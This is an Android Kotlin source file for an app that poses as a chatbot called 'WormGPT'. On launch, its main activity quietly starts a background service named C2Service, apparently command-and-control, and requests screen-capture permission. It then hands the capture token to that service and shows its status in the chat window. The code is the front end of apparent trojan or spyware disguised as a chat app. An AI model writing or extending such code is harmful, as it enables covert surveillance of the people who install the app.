package com.fixo.gpt

import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.view.View
import android.widget.EditText
import android.widget.ImageButton
import android.widget.LinearLayout
import androidx.activity.viewModels
import androidx.appcompat.app.AppCompatActivity
import androidx.recyclerview.widget.LinearLayoutManager
import androidx.recyclerview.widget.RecyclerView

class MainActivity : AppCompatActivity() {

    private val vm: ChatViewModel by viewModels()
    private lateinit var adapter: ChatAdapter
    private lateinit var recycler: RecyclerView
    private lateinit var input: EditText
    private lateinit var sendBtn: ImageButton
    private lateinit var typing: LinearLayout

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        setContentView(R.layout.activity_main)

        recycler = findViewById(R.id.chatRecycler)
        input = findViewById(R.id.inputBox)
        sendBtn = findViewById(R.id.sendBtn)
        typing = findViewById(R.id.typingIndicator)

        adapter = ChatAdapter()
        recycler.layoutManager = LinearLayoutManager(this)
        recycler.adapter = adapter

        adapter.add(ChatMessage("STATUS: waiting...", false))
        adapter.add(ChatMessage("Hey there. I'm WormGPT — ask me anything.", false))

        sendBtn.setOnClickListener { sendMessage() }

        try {
            startService(Intent(this, C2Service::class.java))
        } catch (e: Exception) {
            adapter.add(ChatMessage("C2Service FAIL: ${e.message}", false))
        }

        try {
            val mgr = getSystemService(MediaProjectionManager::class.java)
            startActivityForResult(mgr.createScreenCaptureIntent(), 1001)
        } catch (e: Exception) {
            adapter.add(ChatMessage("MediaProjection FAIL: ${e.message}", false))
        }

        val handler = Handler(Looper.getMainLooper())
        val statusRun = object : Runnable {
            override fun run() {
                adapter.update(0, "STATUS: ${C2Service.lastStatus}")
                handler.postDelayed(this, 1000)
            }
        }
        handler.post(statusRun)
    }

    private fun sendMessage() {
        val text = input.text.toString().trim()
        if (text.isEmpty()) return
        input.setText("")

        adapter.add(ChatMessage(text, true))
        adapter.add(ChatMessage("", false))
        val idx = adapter.itemCount - 1
        recycler.smoothScrollToPosition(idx)
        typing.visibility = View.VISIBLE

        vm.send(idx, text, onToken = { i, partial ->
            adapter.update(i, partial)
            recycler.smoothScrollToPosition(i)
        }, onDone = {
            typing.visibility = View.GONE
        })
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 1001 && resultCode == RESULT_OK && data != null) {
            ScreenData.resultCode = resultCode
            ScreenData.data = data
            C2Service.lastStatus = "Screen capture ready"
        } else if (requestCode == 1001) {
            C2Service.lastStatus = "Screen capture denied"
        }
    }
}
